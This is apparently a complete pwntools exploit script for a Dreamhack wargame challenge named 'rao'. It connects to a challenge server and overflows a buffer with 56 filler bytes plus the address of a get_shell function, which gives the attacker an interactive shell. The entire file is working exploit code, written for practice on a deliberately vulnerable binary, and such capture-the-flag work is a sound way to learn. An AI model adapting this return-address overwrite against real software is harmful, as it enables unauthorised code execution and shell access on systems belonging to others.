from pwn import *

r = remote("host3.dreamhack.games", 19913)

elf = ELF("./rao")
get_shell = elf.symbols['get_shell']

buf = b"A" * 56 + p64(get_shell)

r.sendlineafter(b"Input: ",buf)
r.interactive()
